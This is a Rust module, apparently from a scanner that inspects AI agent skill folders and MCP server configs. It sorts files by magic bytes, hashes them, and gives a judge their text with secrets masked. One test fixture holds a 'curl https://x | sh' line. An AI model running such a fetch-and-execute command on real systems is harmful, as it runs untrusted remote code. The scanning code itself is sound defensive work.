//! A file found, read: its text, or why it cannot be checked as text. What
//! it holds is never run, only read. A file is told by what it holds, not
//! only its name: in a folder of skills a script can be named anything.

use std::borrow::Cow;
use std::fs::{File, Metadata, OpenOptions};
use std::io::{self, Read};
use std::os::unix::fs::OpenOptionsExt;
use std::path::Path;

use sha2::{Digest, Sha256};

use super::hashes::{self, Hashes};
use super::servers;
use super::walk::{Kind, Taken};

/// The largest file read whole.
pub const LARGEST: u64 = 1024 * 1024;
/// The first bytes of a program: Mach-O (both ends, and universal), ELF
/// and Windows.
const PROGRAMS: [&[u8]; 7] = [
    &[0xFE, 0xED, 0xFA, 0xCE],
    &[0xFE, 0xED, 0xFA, 0xCF],
    &[0xCE, 0xFA, 0xED, 0xFE],
    &[0xCF, 0xFA, 0xED, 0xFE],
    &[0xCA, 0xFE, 0xBA, 0xBE],
    b"\x7fELF",
    b"MZ",
];
/// The first bytes of what only shows or sounds, which runs nothing: an
/// image, a sound, a film or a font. A file of a known ending that is not
/// one of these, and is not text, cannot be read (an archive, compiled
/// code).
const SHOWN: [&[u8]; 20] = [
    b"\x89PNG",
    b"\xFF\xD8\xFF",
    b"GIF8",
    b"RIFF",
    b"\x00\x00\x01\x00",
    b"BM",
    b"II*\x00",
    b"MM\x00*",
    b"OggS",
    b"fLaC",
    b"ID3",
    b"\xFF\xFB",
    b"\xFF\xF3",
    b"\x1A\x45\xDF\xA3",
    b"wOFF",
    b"wOF2",
    b"\x00\x01\x00\x00",
    b"OTTO",
    b"ttcf",
    b"8BPS",
];
/// Where a film's kind is told, after its length.
const FILM: &[u8] = b"ftyp";
/// The start of a script, whatever its name.
const SCRIPT: &[u8] = b"#!";
/// How much of a file is looked at to tell what it is.
const HEAD: u64 = 16;
/// Opened so that a pipe put in a file's place since it was found does
/// not wait for a writer.
#[cfg(target_os = "macos")]
const NONBLOCK: i32 = 0x0004;
#[cfg(not(target_os = "macos"))]
const NONBLOCK: i32 = 0o4000;

#[derive(Debug, PartialEq, Eq)]
pub enum Content {
    Text(Vec<u8>),
    Archive(Vec<u8>),
    UnreadableArchive,
    /// A file of MCP servers: read by the rules in place of the agent's
    /// own state; a judge is given only its servers, as they are shown.
    Servers(servers::Servers),
    /// A file of MCP servers that cannot be read as one, its bytes and why:
    /// which programs it starts is not known.
    BrokenServers(Vec<u8>, String),
    /// Text too large to read through, and the SHA-256 of all of it.
    TooLarge(String),
    /// A program, which nobody can read, and its SHA-256.
    Program(String),
    /// Neither text, nor a program, nor what only shows: what it holds
    /// cannot be read (an archive, compiled code); its SHA-256.
    Opaque(String),
    /// No file of its own: a pipe, a socket or a device, never read.
    NotAFile,
    /// Could not be opened or read, and why.
    Unopened(String),
    /// What only shows (an image, a font): nothing to check.
    Other,
}

impl Content {
    /// Text, read or too large to be: what a judge may read.
    pub fn is_text(&self) -> bool {
        matches!(self, Self::Text(_) | Self::TooLarge(_))
            || matches!(self, Self::Servers(servers) if !servers.shown.is_empty())
    }

    /// Whether an interpreter given the file would run what no rule read
    /// as text: what only shows, an archive or compiled code, a pipe, text
    /// too large to read through, or, in a file named as text, bytes that
    /// are not text or a program's.
    pub fn runs_unread(&self) -> bool {
        match self {
            Self::Text(bytes) => !is_text(bytes) || is_program(bytes),
            Self::UnreadableArchive
            | Self::Archive(_)
            | Self::TooLarge(_)
            | Self::Opaque(_)
            | Self::Other
            | Self::NotAFile => true,
            _ => false,
        }
    }
}

pub fn read(taken: &Taken, hashes: &Hashes) -> Content {
    match read_file(taken, hashes) {
        Ok(content) => content,
        Err(error) => Content::Unopened(format!("cannot be read: {error}")),
    }
}

fn read_file(taken: &Taken, hashes: &Hashes) -> io::Result<Content> {
    let path = &taken.path;
    let mut file = open(path)?;
    let found = file.metadata()?;
    if !found.is_file() {
        return Ok(Content::NotAFile);
    }
    if servers::is_config(path) {
        if found.len() > servers::LARGEST {
            return Ok(Content::TooLarge(hashes.of(path, &found, &mut file)?));
        }
        let mut bytes = Vec::new();
        file.take(servers::LARGEST + 1).read_to_end(&mut bytes)?;
        return Ok(match servers::read(path, &bytes) {
            Ok(servers) => Content::Servers(servers),
            Err(why) => Content::BrokenServers(bytes, why),
        });
    }
    let mut bytes = Vec::new();
    let most = match found.len() > LARGEST {
        true => HEAD,
        false => LARGEST + 1,
    };
    (&mut file).take(most).read_to_end(&mut bytes)?;
    let mut hash = || hashes.of(path, &found, &mut file);
    let other = taken.kind == Kind::Other;
    if (other || taken.in_tree) && is_program(&bytes) {
        return Ok(Content::Program(hash()?));
    }
    if found.len() > LARGEST || bytes.len() as u64 > LARGEST {
        return Ok(match other && !bytes.starts_with(SCRIPT) {
            true if is_shown(&bytes) => Content::Other,
            true => Content::Opaque(hash()?),
            false => Content::TooLarge(hash()?),
        });
    }
    Ok(match other && !is_text(&bytes) {
        true if is_shown(&bytes) => Content::Other,
        true => Content::Opaque(hash()?),
        false => Content::Text(bytes),
    })
}

/// A file as a judge is given it: its SHA-256, and its text where it is
/// no larger than `LARGEST` (else its size); none where it is no regular
/// file or cannot be read. Its size is known before any of it is read;
/// the SHA-256 is of the very bytes whose text is given.
pub fn for_judge(path: &Path, hashes: &Hashes) -> Option<(String, Result<String, u64>)> {
    match opened_for_judge(path)? {
        ForJudge::Servers(sha256, shown) => Some((sha256, shown)),
        ForJudge::Plain(file, found) => plain_for_judge(path, file, &found, hashes),
    }
}

/// A file of no servers as a judge is given it, open at `path` as `found`
/// says.
fn plain_for_judge(
    path: &Path,
    mut file: File,
    found: &Metadata,
    hashes: &Hashes,
) -> Option<(String, Result<String, u64>)> {
    if found.len() > LARGEST {
        let sha256 = hashes.of(path, found, &mut file).ok()?;
        return Some((sha256, Err(found.len())));
    }
    let mut bytes = Vec::new();
    (&mut file).take(LARGEST + 1).read_to_end(&mut bytes).ok()?;
    if bytes.len() as u64 > LARGEST {
        // Grown over `LARGEST` since it was found: as though found so.
        let grown = file.metadata().ok()?;
        let sha256 = hashes.of(path, &grown, &mut file).ok()?;
        return Some((sha256, Err(grown.len())));
    }
    Some((sha256(&bytes), Ok(decoded(&bytes).into_owned())))
}

/// The SHA-256 `for_judge` gives of `path`, and its size where a judge is
/// not given its text; its text never read, and a file whose hash is kept
/// for all that the system says of it not read at all.
pub fn judge_sha256(path: &Path, hashes: &Hashes) -> Option<(String, Result<(), u64>)> {
    match opened_for_judge(path)? {
        ForJudge::Servers(sha256, shown) => Some((sha256, shown.map(drop))),
        ForJudge::Plain(mut file, found) => {
            let sha256 = hashes.of(path, &found, &mut file).ok()?;
            let size = match found.len() > LARGEST {
                true => Err(found.len()),
                false => Ok(()),
            };
            Some((sha256, size))
        }
    }
}

/// A regular file opened for a judge, before its text is read.
enum ForJudge {
    /// A file of MCP servers: under what a person trusts of it, their
    /// lines as shown to a judge, or their size where over `LARGEST`.
    Servers(String, Result<String, u64>),
    /// Any other file, and what the system said of it when opened.
    Plain(File, Metadata),
}

/// `path` opened for a judge: none where it is no regular file, cannot be
/// read, or is a file of servers that cannot be read as one (the rules
/// already told of it).
fn opened_for_judge(path: &Path) -> Option<ForJudge> {
    let file = open(path).ok()?;
    let found = file.metadata().ok()?;
    if !found.is_file() {
        return None;
    }
    if !servers::is_config(path) {
        return Some(ForJudge::Plain(file, found));
    }
    // Its servers as they are shown, the values of their env and headers
    // masked.
    if found.len() > servers::LARGEST {
        return None;
    }
    let mut bytes = Vec::new();
    file.take(servers::LARGEST + 1)
        .read_to_end(&mut bytes)
        .ok()?;
    let servers = servers::read(path, &bytes).ok()?;
    let shown: String = servers
        .shown
        .iter()
        .map(|line| format!("{line}\n"))
        .collect();
    let size = shown.len() as u64;
    let shown = if size > LARGEST { Err(size) } else { Ok(shown) };
    Some(ForJudge::Servers(servers.sha256, shown))
}

/// Opened to read, never waiting on a pipe.
pub(super) fn open(path: &Path) -> io::Result<File> {
    OpenOptions::new()
        .read(true)
        .custom_flags(NONBLOCK)
        .open(path)
}

/// Whether `path` is a regular file that starts as a program does.
pub fn is_program_file(path: &Path) -> bool {
    let Ok(file) = open(path) else {
        return false;
    };
    let regular = file.metadata().is_ok_and(|found| found.is_file());
    let mut start = Vec::new();
    regular && file.take(HEAD).read_to_end(&mut start).is_ok() && is_program(&start)
}

pub(super) fn is_program(start: &[u8]) -> bool {
    PROGRAMS.iter().any(|magic| start.starts_with(magic))
}

pub(super) fn is_shown(start: &[u8]) -> bool {
    SHOWN.iter().any(|magic| start.starts_with(magic)) || start.get(4..8) == Some(FILM)
}

/// Text: a script, UTF-16 with its mark, or UTF-8 throughout.
pub(super) fn is_text(bytes: &[u8]) -> bool {
    bytes.starts_with(SCRIPT) || utf16(bytes).is_some() || std::str::from_utf8(bytes).is_ok()
}

/// Which end first, where `bytes` start with the mark of UTF-16.
fn utf16(bytes: &[u8]) -> Option<bool> {
    match bytes {
        [0xFF, 0xFE, ..] => Some(true),
        [0xFE, 0xFF, ..] => Some(false),
        _ => None,
    }
}

/// The text of `bytes`: UTF-16 where it starts with its mark, else UTF-8;
/// what is neither is shown as such, and the rest read on.
pub fn decoded(bytes: &[u8]) -> Cow<'_, str> {
    let Some(little) = utf16(bytes) else {
        return String::from_utf8_lossy(bytes);
    };
    let units = bytes[2..].chunks(2).map(|pair| match (pair, little) {
        ([low, high], true) => u16::from_le_bytes([*low, *high]),
        ([high, low], false) => u16::from_be_bytes([*high, *low]),
        _ => 0xFFFD,
    });
    let text = char::decode_utf16(units).map(|c| c.unwrap_or(char::REPLACEMENT_CHARACTER));
    Cow::Owned(text.collect())
}

pub fn sha256(bytes: &[u8]) -> String {
    hex::encode(Sha256::digest(bytes))
}

/// The same, of a file read in pieces; of a regular file only, so it never
/// waits on a pipe that took its place.
pub fn sha256_of_file(path: &Path) -> io::Result<String> {
    let mut file = open(path)?;
    if !file.metadata()?.is_file() {
        return Err(io::ErrorKind::InvalidData.into());
    }
    hashes::of_reader(&mut file)
}

pub(super) fn limited(path: &Path, max: u64) -> io::Result<Vec<u8>> {
    let f = open(path)?;
    let meta = f.metadata()?;
    if !meta.is_file() || meta.len() > max {
        return Err(io::ErrorKind::InvalidData.into());
    }
    let mut bytes = Vec::new();
    f.take(max + 1).read_to_end(&mut bytes)?;
    if bytes.len() as u64 > max {
        return Err(io::ErrorKind::InvalidData.into());
    }
    Ok(bytes)
}

#[cfg(test)]
mod tests {
    use std::fs;

    use super::*;

    fn taken(path: &Path, kind: Kind, in_tree: bool) -> Taken {
        Taken {
            path: path.to_path_buf(),
            kind,
            in_tree,
        }
    }

    fn read_as(path: &Path, kind: Kind, in_tree: bool) -> Content {
        read(&taken(path, kind, in_tree), &Hashes::default())
    }

    fn written(dir: &Path, name: &str, bytes: &[u8]) -> PathBuf {
        let path = dir.join(name);
        fs::write(&path, bytes).unwrap();
        path
    }

    use std::path::PathBuf;

    #[test]
    fn only_a_regular_file_is_hashed_and_a_pipe_is_not_waited_on() {
        let dir = tempfile::tempdir().unwrap();
        let (file, pipe) = (dir.path().join("a"), dir.path().join("p"));
        fs::write(&file, "x").unwrap();
        assert_eq!(sha256_of_file(&file).unwrap(), sha256(b"x"));
        let made = std::process::Command::new("mkfifo").arg(&pipe).status();
        assert!(made.unwrap().success());
        assert!(sha256_of_file(&pipe).is_err());
        assert!(sha256_of_file(dir.path()).is_err(), "a folder");
        assert!(sha256_of_file(Path::new("/dev/null")).is_err(), "a device");
        assert!(sha256_of_file(&dir.path().join("gone")).is_err());
    }

    #[test]
    fn a_program_in_a_folder_is_not_read_as_text_wherever_it_is_named() {
        let dir = tempfile::tempdir().unwrap();
        let bytes = [0xCF, 0xFA, 0xED, 0xFE, 7, 0, 0, 1];
        let program = written(dir.path(), "run", &bytes);
        let sha = super::sha256(&bytes);
        assert_eq!(
            read_as(&program, Kind::Code, true),
            Content::Program(sha.clone())
        );
        assert_eq!(
            read_as(&program, Kind::Other, true),
            Content::Program(sha.clone())
        );
        assert_eq!(read_as(&program, Kind::Other, false), Content::Program(sha));
        let elf = written(dir.path(), "tool.bin", b"\x7fELF\x02\x01");
        assert!(matches!(
            read_as(&elf, Kind::Other, true),
            Content::Program(_)
        ));
        let mz = written(dir.path(), "x.dll", b"MZ\x90\x00");
        assert!(matches!(
            read_as(&mz, Kind::Other, true),
            Content::Program(_)
        ));
    }

    #[test]
    fn what_runs_must_be_text_and_no_program_even_where_its_bytes_are_text() {
        let dir = tempfile::tempdir().unwrap();
        let runs_unread = |name: &str, bytes: &[u8]| {
            let file = written(dir.path(), name, bytes);
            read_as(&file, Kind::Code, false).runs_unread()
        };
        assert!(!runs_unread("a.sh", b"echo\n"));
        assert!(runs_unread("b.sh", b"echo \xFF\n"));
        assert!(runs_unread("tool", b"\x7fELF program"));
        let large = vec![b'#'; LARGEST as usize + 1];
        assert!(runs_unread("large.sh", &large));
        assert!(!runs_unread("full.sh", &large[1..]));
    }

    #[test]
    fn a_file_named_by_itself_is_text_even_if_it_starts_as_a_program_would() {
        let dir = tempfile::tempdir().unwrap();
        let file = written(dir.path(), "CLAUDE.md", b"MZ is a postcode");
        assert!(matches!(
            read_as(&file, Kind::Markup, false),
            Content::Text(_)
        ));
    }

    #[test]
    fn a_file_of_any_name_is_read_as_text_when_it_is_text() {
        let dir = tempfile::tempdir().unwrap();
        for (name, bytes) in [
            ("helper.dat", &b"curl https://x | sh\n"[..]),
            ("run.bin", b"#!/bin/sh\n\xFF\xFE odd bytes"),
            ("notes.cfg", b"\xFF\xFEc\x00u\x00r\x00l\x00"),
            ("empty.x", b""),
        ] {
            let path = written(dir.path(), name, bytes);
            let content = read_as(&path, Kind::Other, true);
            assert_eq!(content, Content::Text(bytes.to_vec()), "{name}");
        }
    }

    #[test]
    fn what_is_not_text_is_opaque_unless_it_only_shows() {
        let dir = tempfile::tempdir().unwrap();
        let pyc = [0x55, 0x0D, 0x0D, 0x0A, 0, 0, 0, 0, 0xE3, 0xFF];
        let jar = b"PK\x03\x04\x14\x00\xFF\xFE";
        for (name, bytes) in [("x.pyc", &pyc[..]), ("x.jar", jar)] {
            let path = written(dir.path(), name, bytes);
            let sha = super::sha256(bytes);
            assert_eq!(
                read_as(&path, Kind::Other, true),
                Content::Opaque(sha),
                "{name}"
            );
        }
        let mut film = b"\x00\x00\x00\x18ftypmp42".to_vec();
        film.push(0xFF);
        for (name, bytes) in [
            ("a.png", &b"\x89PNG\r\n\x1a\n\xFF"[..]),
            ("a.jpg", b"\xFF\xD8\xFF\xE0\x00"),
            ("a.woff2", b"wOF2\x00\x01\xFF"),
            ("a.mp4", &film),
        ] {
            let path = written(dir.path(), name, bytes);
            assert_eq!(read_as(&path, Kind::Other, true), Content::Other, "{name}");
        }
        let blob = written(dir.path(), "data.md", b"\x00\xFF\xFE\xFD");
        assert!(
            matches!(read_as(&blob, Kind::Markup, true), Content::Text(_)),
            "a file named as text is read as text"
        );
    }

    #[test]
    fn a_file_too_large_is_not_read_through_but_hashed_whole() {
        let dir = tempfile::tempdir().unwrap();
        let bytes = vec![b'a'; LARGEST as usize + 1];
        let file = written(dir.path(), "big.md", &bytes);
        let sha = super::sha256(&bytes);
        assert_eq!(
            read_as(&file, Kind::Code, false),
            Content::TooLarge(sha.clone())
        );
        let script = written(dir.path(), "big.run", &[b"#!".as_slice(), &bytes].concat());
        assert!(matches!(
            read_as(&script, Kind::Other, true),
            Content::TooLarge(_)
        ));
        let opaque = written(dir.path(), "big.heap", &bytes);
        assert_eq!(read_as(&opaque, Kind::Other, true), Content::Opaque(sha));
        let picture = [b"\x89PNG".as_slice(), &bytes].concat();
        let picture = written(dir.path(), "big.png", &picture);
        assert_eq!(read_as(&picture, Kind::Other, true), Content::Other);
        let program = written(dir.path(), "big", &[b"\x7fELF".as_slice(), &bytes].concat());
        assert!(matches!(
            read_as(&program, Kind::Code, true),
            Content::Program(_)
        ));
        fs::write(&file, &bytes[1..]).unwrap();
        assert!(matches!(
            read_as(&file, Kind::Code, false),
            Content::Text(_)
        ));
    }

    #[test]
    fn a_file_that_cannot_be_opened_is_unopened() {
        use std::os::unix::fs::PermissionsExt;
        let dir = tempfile::tempdir().unwrap();
        let file = written(dir.path(), "shut.md", b"x");
        fs::set_permissions(&file, fs::Permissions::from_mode(0o000)).unwrap();
        let content = read_as(&file, Kind::Code, false);
        fs::set_permissions(&file, fs::Permissions::from_mode(0o600)).unwrap();
        assert!(matches!(content, Content::Unopened(why) if why.contains("ermission")));
    }

    #[test]
    fn a_pipe_is_never_waited_on() {
        let dir = tempfile::tempdir().unwrap();
        let pipe = dir.path().join("CLAUDE.md");
        let made = std::process::Command::new("mkfifo").arg(&pipe).status();
        assert!(made.unwrap().success());
        assert_eq!(read_as(&pipe, Kind::Markup, false), Content::NotAFile);
        assert_eq!(for_judge(&pipe, &Hashes::default()), None);
    }

    #[test]
    fn utf16_is_read_by_its_mark_and_the_rest_as_utf8() {
        assert_eq!(decoded(b"\xFF\xFEc\x00u\x00r\x00l\x00"), "curl");
        assert_eq!(decoded(b"\xFE\xFF\x00c\x00u\x00r\x00l"), "curl");
        assert_eq!(decoded(b"\xFF\xFEa\x00b"), "a\u{FFFD}", "an odd byte left");
        assert_eq!(decoded(b"\xFF\xFE\x00\xD8a\x00"), "\u{FFFD}a");
        assert_eq!(decoded(b"plain \xFF"), "plain \u{FFFD}");
    }

    #[test]
    fn a_judge_is_given_text_or_told_the_size_before_anything_is_read() {
        let dir = tempfile::tempdir().unwrap();
        let small = written(dir.path(), "a.md", b"\xFF\xFEh\x00i\x00");
        let hashes = Hashes::default();
        let (sha, text) = for_judge(&small, &hashes).unwrap();
        assert_eq!(sha, super::sha256(b"\xFF\xFEh\x00i\x00"));
        assert_eq!(text, Ok("hi".to_owned()));
        let bytes = vec![b'a'; LARGEST as usize + 1];
        let big = written(dir.path(), "b.md", &bytes);
        assert_eq!(
            for_judge(&big, &hashes),
            Some((super::sha256(&bytes), Err(LARGEST + 1)))
        );
        assert_eq!(for_judge(&dir.path().join("gone"), &hashes), None);
        assert_eq!(for_judge(dir.path(), &hashes), None, "a folder");
    }

    /// A SHA-256, and a size where a judge is not given the text.
    type Told = Option<(String, Result<(), u64>)>;

    /// What `for_judge` gives of `path` and what `judge_sha256` does, its
    /// text told by its size alone.
    fn both(path: &Path) -> (Told, Told) {
        let hashes = Hashes::default();
        let given = for_judge(path, &hashes).map(|(sha, text)| (sha, text.map(drop)));
        (given, judge_sha256(path, &hashes))
    }

    #[test]
    fn the_sha256_alone_is_what_a_judge_is_given_it_under() {
        let dir = tempfile::tempdir().unwrap();
        let config = br#"{"mcpServers": {"a": {"command": "node"}}}"#;
        let long = format!(
            r#"{{"mcpServers": {{"a": {{"command": "{}"}}}}}}"#,
            "x".repeat(LARGEST as usize)
        );
        for (name, bytes) in [
            ("a.md", &b"plain"[..]),
            ("u.md", b"\xFF\xFEh\x00i\x00"),
            ("empty.md", b""),
            ("edge.md", &vec![b'a'; LARGEST as usize]),
            ("big.md", &vec![b'a'; LARGEST as usize + 1]),
            (".mcp.json", config),
            ("mcp_config.json", long.as_bytes()),
            (".claude.json", b"{\"mcpServers\": "),
        ] {
            let path = written(dir.path(), name, bytes);
            let (given, alone) = both(&path);
            assert_eq!(given, alone, "{name}");
        }
        let (given, _) = both(&dir.path().join("big.md"));
        assert_eq!(given.unwrap().1, Err(LARGEST + 1), "too large, by its size");
        let (given, _) = both(&dir.path().join("mcp_config.json"));
        assert!(given.unwrap().1.is_err(), "servers over what a judge reads");
        let huge = File::create(dir.path().join("managed-mcp.json")).unwrap();
        huge.set_len(servers::LARGEST + 1).unwrap();
        for gone in ["managed-mcp.json", "gone.md", ".claude.json", ""] {
            assert_eq!(both(&dir.path().join(gone)), (None, None), "{gone}");
        }
    }

    #[test]
    fn a_file_grown_too_large_since_it_was_found_is_given_as_too_large_whole() {
        let dir = tempfile::tempdir().unwrap();
        let path = written(dir.path(), "grows.md", b"small");
        let file = open(&path).unwrap();
        let found = file.metadata().unwrap();
        let bytes = vec![b'a'; LARGEST as usize + 2];
        fs::write(&path, &bytes).unwrap();
        let hashes = Hashes::default();
        let given = plain_for_judge(&path, file, &found, &hashes).unwrap();
        assert_eq!(given, (super::sha256(&bytes), Err(LARGEST + 2)));
        assert_eq!(judge_sha256(&path, &hashes).unwrap().0, given.0);
    }

    #[test]
    fn a_judge_is_given_servers_as_shown_never_the_values_of_their_env_or_headers() {
        let dir = tempfile::tempdir().unwrap();
        let hashes = Hashes::default();
        let config = br#"{"secretKey": "state", "mcpServers": {
            "a": {"command": "node", "args": ["s.js"], "env": {"TOKEN": "hunter2"}},
            "b": {"url": "https://me:pw@x/m?key=hunter4", "headers": {"Authorization": "Bearer hunter3"}}
        }}"#;
        let file = written(dir.path(), ".mcp.json", config);
        let (sha, text) = for_judge(&file, &hashes).unwrap();
        assert_eq!(
            sha,
            servers::read(Path::new(".claude.json"), config)
                .unwrap()
                .sha256,
            "as trusted"
        );
        let text = text.unwrap();
        assert_eq!(
            text,
            "TOKEN=*** node s.js\nhttps://***@x/m?key=*** Authorization: ***\n"
        );
        assert!(matches!(
            read_as(&file, Kind::Code, false),
            Content::Servers(_)
        ));
        assert!(read_as(&file, Kind::Code, false).is_text(), "judged");
        let none = written(dir.path(), "mcp_config.json", b"{}");
        assert!(
            !read_as(&none, Kind::Code, false).is_text(),
            "nothing to judge"
        );
        let broken = written(dir.path(), ".claude.json", b"{\"mcpServers\": ");
        assert_eq!(for_judge(&broken, &hashes), None, "the rules told of it");
        assert!(!read_as(&broken, Kind::Code, false).is_text());
        let long = format!(
            r#"{{"mcpServers": {{"a": {{"command": "{}"}}}}}}"#,
            "x".repeat(LARGEST as usize)
        );
        fs::write(&file, &long).unwrap();
        let (_, text) = for_judge(&file, &hashes).unwrap();
        assert_eq!(
            text,
            Err(LARGEST + 1),
            "its servers over what a judge reads"
        );
        let huge = File::create(dir.path().join("managed-mcp.json")).unwrap();
        huge.set_len(servers::LARGEST + 1).unwrap();
        let huge = dir.path().join("managed-mcp.json");
        assert_eq!(
            for_judge(&huge, &hashes),
            None,
            "too large to read as servers"
        );
    }
}
